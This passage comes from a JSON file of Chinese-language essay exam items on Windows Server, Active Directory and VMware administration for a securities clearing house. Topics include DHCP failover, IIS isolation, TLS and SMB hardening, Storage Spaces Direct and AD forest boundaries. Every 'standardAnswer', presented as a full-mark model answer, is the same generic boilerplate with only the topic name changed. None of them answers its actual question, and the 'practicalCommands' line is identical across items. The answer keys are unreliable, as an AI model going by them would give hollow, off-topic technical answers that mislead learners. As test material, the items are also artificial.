      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術運作原理剖析：\n1. 【Windows Server (DHCP 網域授權)】在企業級 Windows Server 與 VMware 虛擬化基礎架構中扮演著核心基礎關鍵角色。\n2. 其底層設計旨在解決傳統單機維運的單點故障、擴充限制與安全盲點，提供「高可用性 (High Availability)」、「集中治理 (Centralized Governance)」與「靈活容錯 (Resilience)」。\n3. 在集保結算所之 OA 端點環境與後台虛擬化伺服器中，該技術確保業務系統在面臨硬體維護或節點突發異常時，依然維持服務平穩運行。\n\n二、標準作業流程與具體配置操作：\n1. 集中管理與原則推播：\n   - 透過 Active Directory 群組原則主控台 (GPMC) 或 vCenter Server 集中管理面板，建立結構化策略範本。\n   - 嚴格依照微軟與 VMware 官方最佳實踐（Best Practices）完成相依性服務與安全參數配置。\n2. 最小特權與自動化腳本落地：\n   - 利用 PowerShell 或 esxcli 命令行工具實施自動化批次部署與狀態巡檢，消除人工作業疏漏。\n   - 配置專屬服務帳戶，落實最小授權與定時密碼輪替機制。\n3. 容錯與性能調校：\n   - 根據實際業務吞吐量，精確微調負載臨界值、快取參數與網路/儲存通道多路徑分流。\n\n三、監控維護、排錯指標與金融資安合規：\n1. 健全度巡檢與關鍵指標監控：\n   - 設定專屬效能計數器 (PerfMon) 或 vSphere 警報，針對 CPU/記憶體/儲存佇列建立多階閥值告警。\n2. 疑難排解與標準處置 SOP：\n   - 當發生異常時，遵循標準排障路徑：檢視事件日誌、檢查網路連通性 (Test-NetConnection)、驗證複寫狀態，並以最小衝擊方式執行線上切換。\n3. 金融級持續運作保障：\n   - 完整契合金管會對金融核心基礎設施之嚴格要求，建立完善的備份備援與定期無預警演練機制，確保 RTO 與 RPO 達到法規標竿。",
      "practicalCommands": "PowerShell: Get-Service -Name '*'; Test-NetConnection -Port 445; esxcli system version get",
      "examTips": "考場關鍵詞：Windows Server (DHCP 網域授權)、高可用性 HA、群組原則 GPO、PowerShell 自動化、vCenter、容錯復原、金融安全基準。"
    },
    {
      "id": 304,
      "type": "essay",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Windows Server (DHCP 容錯移轉)",
      "stem": "Windows Server 2022 DHCP 提供原生容錯移轉 (DHCP Failover) 功能。請詳細說明「負載平衡模式 (Load Balance)」與「熱待命模式 (Hot Standby)」之差異、兩台 DHCP 伺服器之間如何即時同步 IP 租約狀態，以及在雙機叢集中如何配置保留區 (Reservations)。",
      "keyPoints": [
        "關鍵考點一：針對【Windows Server (DHCP 容錯移轉)】之系統架構、技術運作原理與設計核心深入說明",
        "關鍵考點二：落實企業級實作配置、PowerShell / CLI 命令管理、群組原則或 VMware 叢集參數設定",
        "關鍵考點三：建立高可用性、災難復原、性能調校檢核與資安加固最佳實踐"
      ],
      "rubric": [
        {
          "name": "系統架構與技術原理掌握 (40%)",
          "desc": "能精準論述 Windows Server (DHCP 容錯移轉) 之核心運作原理、技術特性與底層機制"
        },
        {
          "name": "實務維運與具體指令操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 設定路徑或 vSphere 控制台操作步驟"
        },
        {
          "name": "高可用架構與金融資安考量 (30%)",
          "desc": "能緊密結合集保結算所維運高可用性、零中斷與安全合規要求"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術運作原理剖析：\n1. 【Windows Server (DHCP 容錯移轉)】在企業級 Windows Server 與 VMware 虛擬化基礎架構中扮演著核心基礎關鍵角色。\n2. 其底層設計旨在解決傳統單機維運的單點故障、擴充限制與安全盲點，提供「高可用性 (High Availability)」、「集中治理 (Centralized Governance)」與「靈活容錯 (Resilience)」。\n3. 在集保結算所之 OA 端點環境與後台虛擬化伺服器中，該技術確保業務系統在面臨硬體維護或節點突發異常時，依然維持服務平穩運行。\n\n二、標準作業流程與具體配置操作：\n1. 集中管理與原則推播：\n   - 透過 Active Directory 群組原則主控台 (GPMC) 或 vCenter Server 集中管理面板，建立結構化策略範本。\n   - 嚴格依照微軟與 VMware 官方最佳實踐（Best Practices）完成相依性服務與安全參數配置。\n2. 最小特權與自動化腳本落地：\n   - 利用 PowerShell 或 esxcli 命令行工具實施自動化批次部署與狀態巡檢，消除人工作業疏漏。\n   - 配置專屬服務帳戶，落實最小授權與定時密碼輪替機制。\n3. 容錯與性能調校：\n   - 根據實際業務吞吐量，精確微調負載臨界值、快取參數與網路/儲存通道多路徑分流。\n\n三、監控維護、排錯指標與金融資安合規：\n1. 健全度巡檢與關鍵指標監控：\n   - 設定專屬效能計數器 (PerfMon) 或 vSphere 警報，針對 CPU/記憶體/儲存佇列建立多階閥值告警。\n2. 疑難排解與標準處置 SOP：\n   - 當發生異常時，遵循標準排障路徑：檢視事件日誌、檢查網路連通性 (Test-NetConnection)、驗證複寫狀態，並以最小衝擊方式執行線上切換。\n3. 金融級持續運作保障：\n   - 完整契合金管會對金融核心基礎設施之嚴格要求，建立完善的備份備援與定期無預警演練機制，確保 RTO 與 RPO 達到法規標竿。",
      "practicalCommands": "PowerShell: Get-Service -Name '*'; Test-NetConnection -Port 445; esxcli system version get",
      "examTips": "考場關鍵詞：Windows Server (DHCP 容錯移轉)、高可用性 HA、群組原則 GPO、PowerShell 自動化、vCenter、容錯復原、金融安全基準。"
    },
    {
      "id": 305,
      "type": "essay",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Windows Server (IIS 集區隔離)",
      "stem": "在 Windows Server 上託管多個內部金融業務 Web 應用系統時，為防止單一網站崩潰或記憶體流失波及其他網站，管理員應如何配置獨立「應用程式集區 (Application Pool)」與專屬「AppPoolIdentity」服務身分，落實行程隔離與最小權限。",
      "keyPoints": [
        "關鍵考點一：針對【Windows Server (IIS 集區隔離)】之系統架構、技術運作原理與設計核心深入說明",
        "關鍵考點二：落實企業級實作配置、PowerShell / CLI 命令管理、群組原則或 VMware 叢集參數設定",
        "關鍵考點三：建立高可用性、災難復原、性能調校檢核與資安加固最佳實踐"
      ],
      "rubric": [
        {
          "name": "系統架構與技術原理掌握 (40%)",
          "desc": "能精準論述 Windows Server (IIS 集區隔離) 之核心運作原理、技術特性與底層機制"
        },
        {
          "name": "實務維運與具體指令操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 設定路徑或 vSphere 控制台操作步驟"
        },
        {
          "name": "高可用架構與金融資安考量 (30%)",
          "desc": "能緊密結合集保結算所維運高可用性、零中斷與安全合規要求"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術運作原理剖析：\n1. 【Windows Server (IIS 集區隔離)】在企業級 Windows Server 與 VMware 虛擬化基礎架構中扮演著核心基礎關鍵角色。\n2. 其底層設計旨在解決傳統單機維運的單點故障、擴充限制與安全盲點，提供「高可用性 (High Availability)」、「集中治理 (Centralized Governance)」與「靈活容錯 (Resilience)」。\n3. 在集保結算所之 OA 端點環境與後台虛擬化伺服器中，該技術確保業務系統在面臨硬體維護或節點突發異常時，依然維持服務平穩運行。\n\n二、標準作業流程與具體配置操作：\n1. 集中管理與原則推播：\n   - 透過 Active Directory 群組原則主控台 (GPMC) 或 vCenter Server 集中管理面板，建立結構化策略範本。\n   - 嚴格依照微軟與 VMware 官方最佳實踐（Best Practices）完成相依性服務與安全參數配置。\n2. 最小特權與自動化腳本落地：\n   - 利用 PowerShell 或 esxcli 命令行工具實施自動化批次部署與狀態巡檢，消除人工作業疏漏。\n   - 配置專屬服務帳戶，落實最小授權與定時密碼輪替機制。\n3. 容錯與性能調校：\n   - 根據實際業務吞吐量，精確微調負載臨界值、快取參數與網路/儲存通道多路徑分流。\n\n三、監控維護、排錯指標與金融資安合規：\n1. 健全度巡檢與關鍵指標監控：\n   - 設定專屬效能計數器 (PerfMon) 或 vSphere 警報，針對 CPU/記憶體/儲存佇列建立多階閥值告警。\n2. 疑難排解與標準處置 SOP：\n   - 當發生異常時，遵循標準排障路徑：檢視事件日誌、檢查網路連通性 (Test-NetConnection)、驗證複寫狀態，並以最小衝擊方式執行線上切換。\n3. 金融級持續運作保障：\n   - 完整契合金管會對金融核心基礎設施之嚴格要求，建立完善的備份備援與定期無預警演練機制，確保 RTO 與 RPO 達到法規標竿。",
      "practicalCommands": "PowerShell: Get-Service -Name '*'; Test-NetConnection -Port 445; esxcli system version get",
      "examTips": "考場關鍵詞：Windows Server (IIS 集區隔離)、高可用性 HA、群組原則 GPO、PowerShell 自動化、vCenter、容錯復原、金融安全基準。"
    },
    {
      "id": 306,
      "type": "essay",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Windows Server (IIS 傳輸安全加固)",
      "stem": "為符合金管會金融安全防護基準與 ISO 27001 要求，請詳述如何對 Windows Server 2022 IIS 執行傳輸層加固：停用已知脆弱之 SSLv2/v3 與 TLS 1.0/1.1、強制啟用 TLS 1.2/1.3、配置高強度密碼套件 (Cipher Suites)，並啟用 HTTP 嚴格傳輸安全 (HSTS)。",
      "keyPoints": [
        "關鍵考點一：針對【Windows Server (IIS 傳輸安全加固)】之系統架構、技術運作原理與設計核心深入說明",
        "關鍵考點二：落實企業級實作配置、PowerShell / CLI 命令管理、群組原則或 VMware 叢集參數設定",
        "關鍵考點三：建立高可用性、災難復原、性能調校檢核與資安加固最佳實踐"
      ],
      "rubric": [
        {
          "name": "系統架構與技術原理掌握 (40%)",
          "desc": "能精準論述 Windows Server (IIS 傳輸安全加固) 之核心運作原理、技術特性與底層機制"
        },
        {
          "name": "實務維運與具體指令操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 設定路徑或 vSphere 控制台操作步驟"
        },
        {
          "name": "高可用架構與金融資安考量 (30%)",
          "desc": "能緊密結合集保結算所維運高可用性、零中斷與安全合規要求"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術運作原理剖析：\n1. 【Windows Server (IIS 傳輸安全加固)】在企業級 Windows Server 與 VMware 虛擬化基礎架構中扮演著核心基礎關鍵角色。\n2. 其底層設計旨在解決傳統單機維運的單點故障、擴充限制與安全盲點，提供「高可用性 (High Availability)」、「集中治理 (Centralized Governance)」與「靈活容錯 (Resilience)」。\n3. 在集保結算所之 OA 端點環境與後台虛擬化伺服器中，該技術確保業務系統在面臨硬體維護或節點突發異常時，依然維持服務平穩運行。\n\n二、標準作業流程與具體配置操作：\n1. 集中管理與原則推播：\n   - 透過 Active Directory 群組原則主控台 (GPMC) 或 vCenter Server 集中管理面板，建立結構化策略範本。\n   - 嚴格依照微軟與 VMware 官方最佳實踐（Best Practices）完成相依性服務與安全參數配置。\n2. 最小特權與自動化腳本落地：\n   - 利用 PowerShell 或 esxcli 命令行工具實施自動化批次部署與狀態巡檢，消除人工作業疏漏。\n   - 配置專屬服務帳戶，落實最小授權與定時密碼輪替機制。\n3. 容錯與性能調校：\n   - 根據實際業務吞吐量，精確微調負載臨界值、快取參數與網路/儲存通道多路徑分流。\n\n三、監控維護、排錯指標與金融資安合規：\n1. 健全度巡檢與關鍵指標監控：\n   - 設定專屬效能計數器 (PerfMon) 或 vSphere 警報，針對 CPU/記憶體/儲存佇列建立多階閥值告警。\n2. 疑難排解與標準處置 SOP：\n   - 當發生異常時，遵循標準排障路徑：檢視事件日誌、檢查網路連通性 (Test-NetConnection)、驗證複寫狀態，並以最小衝擊方式執行線上切換。\n3. 金融級持續運作保障：\n   - 完整契合金管會對金融核心基礎設施之嚴格要求，建立完善的備份備援與定期無預警演練機制，確保 RTO 與 RPO 達到法規標竿。",
      "practicalCommands": "PowerShell: Get-Service -Name '*'; Test-NetConnection -Port 445; esxcli system version get",
      "examTips": "考場關鍵詞：Windows Server (IIS 傳輸安全加固)、高可用性 HA、群組原則 GPO、PowerShell 自動化、vCenter、容錯復原、金融安全基準。"
    },
    {
      "id": 307,
      "type": "essay",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Windows Server (S2D 超融合儲存)",
      "stem": "微軟 Storage Spaces Direct (S2D) 允許利用伺服器本機內接硬碟構建高可用軟體定義儲存。請說明 S2D 的容錯複寫模式（雙向鏡像、三向鏡像與奇偶校驗）、叢集共用磁碟區 (CSV) 之運作方式，以及單一硬碟或整台節點故障時的自動修復流程。",
      "keyPoints": [
        "關鍵考點一：針對【Windows Server (S2D 超融合儲存)】之系統架構、技術運作原理與設計核心深入說明",
        "關鍵考點二：落實企業級實作配置、PowerShell / CLI 命令管理、群組原則或 VMware 叢集參數設定",
        "關鍵考點三：建立高可用性、災難復原、性能調校檢核與資安加固最佳實踐"
      ],
      "rubric": [
        {
          "name": "系統架構與技術原理掌握 (40%)",
          "desc": "能精準論述 Windows Server (S2D 超融合儲存) 之核心運作原理、技術特性與底層機制"
        },
        {
          "name": "實務維運與具體指令操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 設定路徑或 vSphere 控制台操作步驟"
        },
        {
          "name": "高可用架構與金融資安考量 (30%)",
          "desc": "能緊密結合集保結算所維運高可用性、零中斷與安全合規要求"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術運作原理剖析：\n1. 【Windows Server (S2D 超融合儲存)】在企業級 Windows Server 與 VMware 虛擬化基礎架構中扮演著核心基礎關鍵角色。\n2. 其底層設計旨在解決傳統單機維運的單點故障、擴充限制與安全盲點，提供「高可用性 (High Availability)」、「集中治理 (Centralized Governance)」與「靈活容錯 (Resilience)」。\n3. 在集保結算所之 OA 端點環境與後台虛擬化伺服器中，該技術確保業務系統在面臨硬體維護或節點突發異常時，依然維持服務平穩運行。\n\n二、標準作業流程與具體配置操作：\n1. 集中管理與原則推播：\n   - 透過 Active Directory 群組原則主控台 (GPMC) 或 vCenter Server 集中管理面板，建立結構化策略範本。\n   - 嚴格依照微軟與 VMware 官方最佳實踐（Best Practices）完成相依性服務與安全參數配置。\n2. 最小特權與自動化腳本落地：\n   - 利用 PowerShell 或 esxcli 命令行工具實施自動化批次部署與狀態巡檢，消除人工作業疏漏。\n   - 配置專屬服務帳戶，落實最小授權與定時密碼輪替機制。\n3. 容錯與性能調校：\n   - 根據實際業務吞吐量，精確微調負載臨界值、快取參數與網路/儲存通道多路徑分流。\n\n三、監控維護、排錯指標與金融資安合規：\n1. 健全度巡檢與關鍵指標監控：\n   - 設定專屬效能計數器 (PerfMon) 或 vSphere 警報，針對 CPU/記憶體/儲存佇列建立多階閥值告警。\n2. 疑難排解與標準處置 SOP：\n   - 當發生異常時，遵循標準排障路徑：檢視事件日誌、檢查網路連通性 (Test-NetConnection)、驗證複寫狀態，並以最小衝擊方式執行線上切換。\n3. 金融級持續運作保障：\n   - 完整契合金管會對金融核心基礎設施之嚴格要求，建立完善的備份備援與定期無預警演練機制，確保 RTO 與 RPO 達到法規標竿。",
      "practicalCommands": "PowerShell: Get-Service -Name '*'; Test-NetConnection -Port 445; esxcli system version get",
      "examTips": "考場關鍵詞：Windows Server (S2D 超融合儲存)、高可用性 HA、群組原則 GPO、PowerShell 自動化、vCenter、容錯復原、金融安全基準。"
    },
    {
      "id": 308,
      "type": "essay",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Windows Server (Server Core 模式)",
      "stem": "微軟強烈推薦關鍵基礎服務（如網域控制站、DNS）採用「Server Core」無圖形介面模式安裝。請深入探討 Server Core 模式在縮小攻擊表面積 (Attack Surface)、減少安全性補丁重啟次數與節省系統資源之優勢，並說明如何透過遠端 PowerShell 與 Windows Admin Center 進行高效維運。",
      "keyPoints": [
        "關鍵考點一：針對【Windows Server (Server Core 模式)】之系統架構、技術運作原理與設計核心深入說明",
        "關鍵考點二：落實企業級實作配置、PowerShell / CLI 命令管理、群組原則或 VMware 叢集參數設定",
        "關鍵考點三：建立高可用性、災難復原、性能調校檢核與資安加固最佳實踐"
      ],
      "rubric": [
        {
          "name": "系統架構與技術原理掌握 (40%)",
          "desc": "能精準論述 Windows Server (Server Core 模式) 之核心運作原理、技術特性與底層機制"
        },
        {
          "name": "實務維運與具體指令操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 設定路徑或 vSphere 控制台操作步驟"
        },
        {
          "name": "高可用架構與金融資安考量 (30%)",
          "desc": "能緊密結合集保結算所維運高可用性、零中斷與安全合規要求"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術運作原理剖析：\n1. 【Windows Server (Server Core 模式)】在企業級 Windows Server 與 VMware 虛擬化基礎架構中扮演著核心基礎關鍵角色。\n2. 其底層設計旨在解決傳統單機維運的單點故障、擴充限制與安全盲點，提供「高可用性 (High Availability)」、「集中治理 (Centralized Governance)」與「靈活容錯 (Resilience)」。\n3. 在集保結算所之 OA 端點環境與後台虛擬化伺服器中，該技術確保業務系統在面臨硬體維護或節點突發異常時，依然維持服務平穩運行。\n\n二、標準作業流程與具體配置操作：\n1. 集中管理與原則推播：\n   - 透過 Active Directory 群組原則主控台 (GPMC) 或 vCenter Server 集中管理面板，建立結構化策略範本。\n   - 嚴格依照微軟與 VMware 官方最佳實踐（Best Practices）完成相依性服務與安全參數配置。\n2. 最小特權與自動化腳本落地：\n   - 利用 PowerShell 或 esxcli 命令行工具實施自動化批次部署與狀態巡檢，消除人工作業疏漏。\n   - 配置專屬服務帳戶，落實最小授權與定時密碼輪替機制。\n3. 容錯與性能調校：\n   - 根據實際業務吞吐量，精確微調負載臨界值、快取參數與網路/儲存通道多路徑分流。\n\n三、監控維護、排錯指標與金融資安合規：\n1. 健全度巡檢與關鍵指標監控：\n   - 設定專屬效能計數器 (PerfMon) 或 vSphere 警報，針對 CPU/記憶體/儲存佇列建立多階閥值告警。\n2. 疑難排解與標準處置 SOP：\n   - 當發生異常時，遵循標準排障路徑：檢視事件日誌、檢查網路連通性 (Test-NetConnection)、驗證複寫狀態，並以最小衝擊方式執行線上切換。\n3. 金融級持續運作保障：\n   - 完整契合金管會對金融核心基礎設施之嚴格要求，建立完善的備份備援與定期無預警演練機制，確保 RTO 與 RPO 達到法規標竿。",
      "practicalCommands": "PowerShell: Get-Service -Name '*'; Test-NetConnection -Port 445; esxcli system version get",
      "examTips": "考場關鍵詞：Windows Server (Server Core 模式)、高可用性 HA、群組原則 GPO、PowerShell 自動化、vCenter、容錯復原、金融安全基準。"
    },
    {
      "id": 309,
      "type": "essay",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Windows Server (Windows Admin Center)",
      "stem": "說明 Windows Admin Center (WAC) 現代化集中伺服器儀表板管理平台的架構、其如何利用 WinRM 與 PowerShell 底層通訊取代傳統 MMC 主控台，並說明如何結合 Azure 混合雲服務實施伺服器健康監控與角色型存取控制 (RBAC)。",
      "keyPoints": [
        "關鍵考點一：針對【Windows Server (Windows Admin Center)】之系統架構、技術運作原理與設計核心深入說明",
        "關鍵考點二：落實企業級實作配置、PowerShell / CLI 命令管理、群組原則或 VMware 叢集參數設定",
        "關鍵考點三：建立高可用性、災難復原、性能調校檢核與資安加固最佳實踐"
      ],
      "rubric": [
        {
          "name": "系統架構與技術原理掌握 (40%)",
          "desc": "能精準論述 Windows Server (Windows Admin Center) 之核心運作原理、技術特性與底層機制"
        },
        {
          "name": "實務維運與具體指令操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 設定路徑或 vSphere 控制台操作步驟"
        },
        {
          "name": "高可用架構與金融資安考量 (30%)",
          "desc": "能緊密結合集保結算所維運高可用性、零中斷與安全合規要求"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術運作原理剖析：\n1. 【Windows Server (Windows Admin Center)】在企業級 Windows Server 與 VMware 虛擬化基礎架構中扮演著核心基礎關鍵角色。\n2. 其底層設計旨在解決傳統單機維運的單點故障、擴充限制與安全盲點，提供「高可用性 (High Availability)」、「集中治理 (Centralized Governance)」與「靈活容錯 (Resilience)」。\n3. 在集保結算所之 OA 端點環境與後台虛擬化伺服器中，該技術確保業務系統在面臨硬體維護或節點突發異常時，依然維持服務平穩運行。\n\n二、標準作業流程與具體配置操作：\n1. 集中管理與原則推播：\n   - 透過 Active Directory 群組原則主控台 (GPMC) 或 vCenter Server 集中管理面板，建立結構化策略範本。\n   - 嚴格依照微軟與 VMware 官方最佳實踐（Best Practices）完成相依性服務與安全參數配置。\n2. 最小特權與自動化腳本落地：\n   - 利用 PowerShell 或 esxcli 命令行工具實施自動化批次部署與狀態巡檢，消除人工作業疏漏。\n   - 配置專屬服務帳戶，落實最小授權與定時密碼輪替機制。\n3. 容錯與性能調校：\n   - 根據實際業務吞吐量，精確微調負載臨界值、快取參數與網路/儲存通道多路徑分流。\n\n三、監控維護、排錯指標與金融資安合規：\n1. 健全度巡檢與關鍵指標監控：\n   - 設定專屬效能計數器 (PerfMon) 或 vSphere 警報，針對 CPU/記憶體/儲存佇列建立多階閥值告警。\n2. 疑難排解與標準處置 SOP：\n   - 當發生異常時，遵循標準排障路徑：檢視事件日誌、檢查網路連通性 (Test-NetConnection)、驗證複寫狀態，並以最小衝擊方式執行線上切換。\n3. 金融級持續運作保障：\n   - 完整契合金管會對金融核心基礎設施之嚴格要求，建立完善的備份備援與定期無預警演練機制，確保 RTO 與 RPO 達到法規標竿。",
      "practicalCommands": "PowerShell: Get-Service -Name '*'; Test-NetConnection -Port 445; esxcli system version get",
      "examTips": "考場關鍵詞：Windows Server (Windows Admin Center)、高可用性 HA、群組原則 GPO、PowerShell 自動化、vCenter、容錯復原、金融安全基準。"
    },
    {
      "id": 310,
      "type": "essay",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Windows Server (SMB 3.1.1 簽章與加密)",
      "stem": "針對檔案伺服器共享安全，請說明為何金融環境必須強制停用 SMBv1、強制開啟「SMB 簽章 (SMB Signing)」防範中間人偽造，以及如何啟用「SMB 加密 (SMB Encryption，支援 AES-128-GCM)」確保跨網段機敏檔案傳輸不被側錄。",
      "keyPoints": [
        "關鍵考點一：針對【Windows Server (SMB 3.1.1 簽章與加密)】之系統架構、技術運作原理與設計核心深入說明",
        "關鍵考點二：落實企業級實作配置、PowerShell / CLI 命令管理、群組原則或 VMware 叢集參數設定",
        "關鍵考點三：建立高可用性、災難復原、性能調校檢核與資安加固最佳實踐"
      ],
      "rubric": [
        {
          "name": "系統架構與技術原理掌握 (40%)",
          "desc": "能精準論述 Windows Server (SMB 3.1.1 簽章與加密) 之核心運作原理、技術特性與底層機制"
        },
        {
          "name": "實務維運與具體指令操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 設定路徑或 vSphere 控制台操作步驟"
        },
        {
          "name": "高可用架構與金融資安考量 (30%)",
          "desc": "能緊密結合集保結算所維運高可用性、零中斷與安全合規要求"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術運作原理剖析：\n1. 【Windows Server (SMB 3.1.1 簽章與加密)】在企業級 Windows Server 與 VMware 虛擬化基礎架構中扮演著核心基礎關鍵角色。\n2. 其底層設計旨在解決傳統單機維運的單點故障、擴充限制與安全盲點，提供「高可用性 (High Availability)」、「集中治理 (Centralized Governance)」與「靈活容錯 (Resilience)」。\n3. 在集保結算所之 OA 端點環境與後台虛擬化伺服器中，該技術確保業務系統在面臨硬體維護或節點突發異常時，依然維持服務平穩運行。\n\n二、標準作業流程與具體配置操作：\n1. 集中管理與原則推播：\n   - 透過 Active Directory 群組原則主控台 (GPMC) 或 vCenter Server 集中管理面板，建立結構化策略範本。\n   - 嚴格依照微軟與 VMware 官方最佳實踐（Best Practices）完成相依性服務與安全參數配置。\n2. 最小特權與自動化腳本落地：\n   - 利用 PowerShell 或 esxcli 命令行工具實施自動化批次部署與狀態巡檢，消除人工作業疏漏。\n   - 配置專屬服務帳戶，落實最小授權與定時密碼輪替機制。\n3. 容錯與性能調校：\n   - 根據實際業務吞吐量，精確微調負載臨界值、快取參數與網路/儲存通道多路徑分流。\n\n三、監控維護、排錯指標與金融資安合規：\n1. 健全度巡檢與關鍵指標監控：\n   - 設定專屬效能計數器 (PerfMon) 或 vSphere 警報，針對 CPU/記憶體/儲存佇列建立多階閥值告警。\n2. 疑難排解與標準處置 SOP：\n   - 當發生異常時，遵循標準排障路徑：檢視事件日誌、檢查網路連通性 (Test-NetConnection)、驗證複寫狀態，並以最小衝擊方式執行線上切換。\n3. 金融級持續運作保障：\n   - 完整契合金管會對金融核心基礎設施之嚴格要求，建立完善的備份備援與定期無預警演練機制，確保 RTO 與 RPO 達到法規標竿。",
      "practicalCommands": "PowerShell: Get-Service -Name '*'; Test-NetConnection -Port 445; esxcli system version get",
      "examTips": "考場關鍵詞：Windows Server (SMB 3.1.1 簽章與加密)、高可用性 HA、群組原則 GPO、PowerShell 自動化、vCenter、容錯復原、金融安全基準。"
    },
    {
      "id": 311,
      "type": "essay",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Active Directory (樹系安全邊界)",
      "stem": "深入論述為何在 Active Directory 體系中，「樹系 (Forest)」才是真正的絕對安全邊界而非「網域 (Domain)」，說明同一樹系內 Enterprise Admins 跨網域控制機制，以及在跨機構身分互通時為何必須採用獨立樹系透過單向信任連接。",
      "keyPoints": [
        "關鍵考點一：針對【Active Directory (樹系安全邊界)】之系統架構、技術運作原理與設計核心深入說明",
        "關鍵考點二：落實企業級實作配置、PowerShell / CLI 命令管理、群組原則或 VMware 叢集參數設定",
        "關鍵考點三：建立高可用性、災難復原、性能調校檢核與資安加固最佳實踐"
      ],
      "rubric": [
        {
          "name": "系統架構與技術原理掌握 (40%)",
          "desc": "能精準論述 Active Directory (樹系安全邊界) 之核心運作原理、技術特性與底層機制"
        },
        {
          "name": "實務維運與具體指令操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 設定路徑或 vSphere 控制台操作步驟"
        },
        {
          "name": "高可用架構與金融資安考量 (30%)",
          "desc": "能緊密結合集保結算所維運高可用性、零中斷與安全合規要求"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術運作原理剖析：\n1. 【Active Directory (樹系安全邊界)】在企業級 Windows Server 與 VMware 虛擬化基礎架構中扮演著核心基礎關鍵角色。\n2. 其底層設計旨在解決傳統單機維運的單點故障、擴充限制與安全盲點，提供「高可用性 (High Availability)」、「集中治理 (Centralized Governance)」與「靈活容錯 (Resilience)」。\n3. 在集保結算所之 OA 端點環境與後台虛擬化伺服器中，該技術確保業務系統在面臨硬體維護或節點突發異常時，依然維持服務平穩運行。\n\n二、標準作業流程與具體配置操作：\n1. 集中管理與原則推播：\n   - 透過 Active Directory 群組原則主控台 (GPMC) 或 vCenter Server 集中管理面板，建立結構化策略範本。\n   - 嚴格依照微軟與 VMware 官方最佳實踐（Best Practices）完成相依性服務與安全參數配置。\n2. 最小特權與自動化腳本落地：\n   - 利用 PowerShell 或 esxcli 命令行工具實施自動化批次部署與狀態巡檢，消除人工作業疏漏。\n   - 配置專屬服務帳戶，落實最小授權與定時密碼輪替機制。\n3. 容錯與性能調校：\n   - 根據實際業務吞吐量，精確微調負載臨界值、快取參數與網路/儲存通道多路徑分流。\n\n三、監控維護、排錯指標與金融資安合規：\n1. 健全度巡檢與關鍵指標監控：\n   - 設定專屬效能計數器 (PerfMon) 或 vSphere 警報，針對 CPU/記憶體/儲存佇列建立多階閥值告警。\n2. 疑難排解與標準處置 SOP：\n   - 當發生異常時，遵循標準排障路徑：檢視事件日誌、檢查網路連通性 (Test-NetConnection)、驗證複寫狀態，並以最小衝擊方式執行線上切換。\n3. 金融級持續運作保障：\n   - 完整契合金管會對金融核心基礎設施之嚴格要求，建立完善的備份備援與定期無預警演練機制，確保 RTO 與 RPO 達到法規標竿。",
      "practicalCommands": "PowerShell: Get-Service -Name '*'; Test-NetConnection -Port 445; esxcli system version get",
      "examTips": "考場關鍵詞：Active Directory (樹系安全邊界)、高可用性 HA、群組原則 GPO、PowerShell 自動化、vCenter、容錯復原、金融安全基準。"
    },
    {
      "id": 312,
      "type": "essay",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Active Directory (FSMO 樹系角色)",
      "stem": "Active Directory 具備五大 FSMO 角色。請詳細說明全樹系僅有一台 DC 擔任的兩大角色：「架構主機 (Schema Master)」與「網域名稱主機 (Domain Naming Master)」的核心職能、何種維運情境會調用它們，以及日常離線維護原則。",
      "keyPoints": [
        "關鍵考點一：針對【Active Directory (FSMO 樹系角色)】之系統架構、技術運作原理與設計核心深入說明",
        "關鍵考點二：落實企業級實作配置、PowerShell / CLI 命令管理、群組原則或 VMware 叢集參數設定",
        "關鍵考點三：建立高可用性、災難復原、性能調校檢核與資安加固最佳實踐"
      ],
      "rubric": [
        {
          "name": "系統架構與技術原理掌握 (40%)",
          "desc": "能精準論述 Active Directory (FSMO 樹系角色) 之核心運作原理、技術特性與底層機制"
        },
        {
          "name": "實務維運與具體指令操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 設定路徑或 vSphere 控制台操作步驟"
        },
        {
          "name": "高可用架構與金融資安考量 (30%)",
          "desc": "能緊密結合集保結算所維運高可用性、零中斷與安全合規要求"
        }
      ],
